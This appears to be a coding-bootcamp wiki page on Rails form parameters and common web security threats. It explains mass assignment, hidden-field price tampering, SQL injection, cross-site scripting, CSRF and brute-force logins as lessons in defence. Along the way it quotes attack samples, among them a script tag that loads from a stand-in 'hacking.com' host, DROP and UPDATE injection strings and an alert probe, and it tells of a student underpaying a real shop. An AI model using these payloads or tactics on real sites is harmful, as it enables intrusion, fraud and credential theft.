###  [Home](https://github.com/mehdizebarjadan/Playing-with-Ruby-on-Rails/wiki)   > [Rails](https://github.com/mehdizebarjadan/Playing-with-Ruby-on-Rails/wiki/Rails-framework) > [Controllers and Views](https://github.com/mehdizebarjadan/Playing-with-Ruby-on-Rails/wiki/Rails-Controllers-and-Views) > Form / Hash Table / Security

## Submitting a Hash Table Using an HTML form

When you observe the codes generated from scaffolding, you'll see that the way they store the information in the form is unique.  For example:

```
<form action='/users/' method='post'>
  ...
  <input type='text' name='user[first_name]' />
  <input type='text' name='user[last_name]' />
  <input type='text' name='user[email]' />
  <input type='text' name='user[birthday]' />
  <input type='text' name='user[age]' />
  <input type='text' name='user[birth_place]' />
  <input type='text' name='user[hobbies]' />
  <input type='text' name='user[favorite_food]' />
  ...
</form>
```
The information submitted then becomes available by calling params[:user][:first_name] and params[:user][:last_name]. Storing all of the user information inside params[:user] allows us to do something like below:
```
User.create(params[:user])
```
Isn't this beautiful?!!!  If you didn't pass the information in the form via an array/hash-table, your code in the controller would have looked more like below.
```
User.create(first_name:params[:first_name], last_name:params[:last_name], email:params[:email], birthday:params[:birthday], age:params[:age], ..., favorite_food: params[:favorite_food])
```
Note that by passing the information via an array/hash-table, your controller is kept extremely concise!

***

## Security

### Potential Security Threat - Important
Now you may be thinking "this is great!  why isn't everyone using it this way?". Submitting an array or a hash table is not something only Rails can do, in fact, all other frameworks/languages can do this as the form submission is handled by the browser and not the app, but before you think this is all good, please know that this could open your app for potential security attacks!

For example, what if someone modified the form (by using Inspect Element and adding some new information, such as user[password] or bypassing product[price]). An attack like this, where hackers add new fields in the form, could cause the hacker to update someone's password, change the price of any particular product (and change it back before someone detects it), etc. The general rule of thumb is that you do NOT trust all the information in the form and you validate them. 

This is one of the reasons why in scaffolding, Rails like to use a private method that filters through the POST information and only allows certain fields to be returned, and to use that filtered data to create a new object instead of purely relying on what the user posted. This is an important concept for you to understand.

A funny story. After teaching this concept to our students, one student searched for a site that may have this security flaw and found one. It took him less than 10 minutes to find the site. It was a simple e-commerce site where you could order different items. This is how the form looked on the site for ordering an item:
```
<form action='....' method='post'>
  <input type='hidden' name='price' value='29.99' />
  <select name='product_quantity'><option>...</option>...</select>
  <input type='submit' value='ORDER' />
</form>
```
Guess what happened when the student used Inspect Element, double clicked on 29.99 and changed it to 0.01, and then clicked on the ORDER button?  :)

How would you prevent a user from telling you what the price was?  ....  ....  One possible way is instead of having price as the hidden attribute, have the product_id as the hidden value and then to pull price directly from the database.  Again the key lesson is to never trust all the information in the form.

### Another Security Threat - MySQL injection
Now, you should also be familiar with another form of attack called 'SQL injection'. Imagine that the user submitted the following information in the user's name: "   '  DROP users '"  and if you weren't using Rail's default Active Record but drafted the SQL statement directly by combining "UPDATE users name = '" and params[:user][:name]!  Note that this would result in your whole users table being dropped!!!  What if the hacker put the following as the user's name:  "   '  UPDATE user SET password = ... '". Note that the hacker could change anyone's password (for example, change someone else's password who is an admin to your password, hack the site, and then change the password back before the admin finds out). The possibilities are limitless.

Now if you're using ActiveRecord, Rails will "sanitize" your params so that this is avoided, but if you're not using ActiveRecord and were generating SQL statements directly, you would need to make sure that your POST data is "sanitized".

### Even Another Security Threat - Injecting Script
Let's say that you built a simple messaging system to your app where people could post different messages to each other.  What if a hacker submitted the following for their message? "Hello. I am nice.  <script src='http://www.hacking.com/listen'></script>".  If the programmer didn't sanitize this data and if this was really sent directly as part of the HTTP response for the browser to render, all browsers of users who are viewing that page would load that script right? What are some malicious things the hacker could do? Here are some possibilities

1. Have the script redirect the user to another site that looks exactly like the former site and ask the user to re-login. Capture their email and password and then see if you can use that information to hack into their personal email accounts, bank accounts, etc.  Or sell this information in the black market.
1. Have the script listen for all keyboard strokes. If you're lucky, your script may be loaded when the user is logging in or even better when they're entering their credit card information!  Since no one would even know that your script is being run behind the scene, no one would suspect that their credit card is being stolen!!!
An easy way to fix whether your site or someone else's site is vulnerable for this is simply to add something like "<script>alert('hacked!')</script>" in one of the input for the form, and see if a JavaScript alert box with the message 'hacked' pop up. If it does, you know you can hack that site.

Luckily, Rails and other frameworks will catch a lot of these hacks/threats, but you should still know what could be possible and how to prevent these attacks should hackers start attacking your site.

***

## More on Security (important - please read very carefully)

### Cross Site Forgery Protection
Note that you're not the only one who can submit information to your site. Anyone in the world can put together a form from any site and send that form to your URL. For example, if you wanted to buy 1M domains through say GoDaddy and you know that GoDaddy processes this request at the URL of ______ and requires the form information of X, Y, and Z, you could write a script to generate this form and send it to that URL. This is exactly how you could write scripts to a lot of tedious repetitive tasks.

Let's say that you want to hack into someone's email account or bank account (not saying you would really want to do this). Let's say that their bank account's login form is sent to URL of ______ and requires post data of email and password. Say that you already knew of the person's email address and had a database of 1M of most commonly used passwords.

Couldn't you write a script to put together a form with the user's email and password out of those 1M records and every 0.001second, submit the form and see if there's any combination that works??? Writing this script would probably take only 10-15 lines of code and if someone's password is not that secure, you could probably hack into their site.

We're not saying you should do this, and in fact, you shouldn't do it (especially when you're at the Dojo), but you should be aware of what hackers can do and how you can prevent your sites from these attacks.

Now how would you prevent this? One of the most prominent ways is to generate an authenticity token (which Rail's form helpers automatically do) for the forms your site generated and to have this match with the server's authenticity token. This can still be hacked (when you get better with TDD, you'll probably be able to figure out how to even hack this). If this is not completely clear yet, please make sure you read the following article:  http://stackoverflow.com/questions/941594/understanding-the-rails-authenticity-token).

### Other Simple Security Flaws
Other than what we have discussed, there are countless ways where your application could be exposed to security threats, such as...

* An app which is not encrypting the password. Surprisingly a lot of sites in the world do not even encrypt the password before saving it in the database! If someone hacked into the database or if you were the owner of the site, they could potentially use that information to see whether they can access the user's bank accounts, email accounts, etc. After all, how many people use the same password for everything?
* An app storing sensitive information in SESSION. Remember that whatever is stored in SESSION can be hacked. Do not store sensitive information such as credit card information or password in the SESSION.
* A web server having a lot of ports open. Later when you learn about setting up a server from scratch, you'll learn about how you can attach a program to different ports of your web server. You may have Apache running on port 80 and have MySQL running on port 3030, etc. Say that you know about a program called XYZ that is often running at port 777 and you know that the program XYZ below version X has a security flaw that allows hackers to get into the web server. You could write a program to ping all the sites in the world if they have that program running on port 777 and if the version fits your criteria, you could hack into that site.
* A framework itself having some security flaws. Back in 2011, there were two reports stating that hackers could hack into ALL Rails application in the world. There was a security flaw in the framework where the hacker could get access to everything (including what's stored in the database) regardless of how well the programmer secured the app! This was a shock to the Rails community and they made a huge announcement to require all version of Rails to be updated to the new version. Now, do you think the hundreds of sites using Rails made this update? Hmmm...  What if you actively looked for a site that has not updated, and hacked into their site? The vulnerability is known and if you searched hard enough, you will probably find how to hack it. We're not saying you should do this, but it is a good lesson on the importance of updating your programs and how not all frameworks are perfect.
The goal of us introducing some of these threats is not to scare you or encourage you to become a hacker, but to know of some common security threats and for you to keep an eye on these things. To become an expert in all the security threats would certainly take years, but you can always keep an eye on these issues and try to be more informed.

Now that we've gotten you a little scared, cautious, or even excited, let's go back into building things!
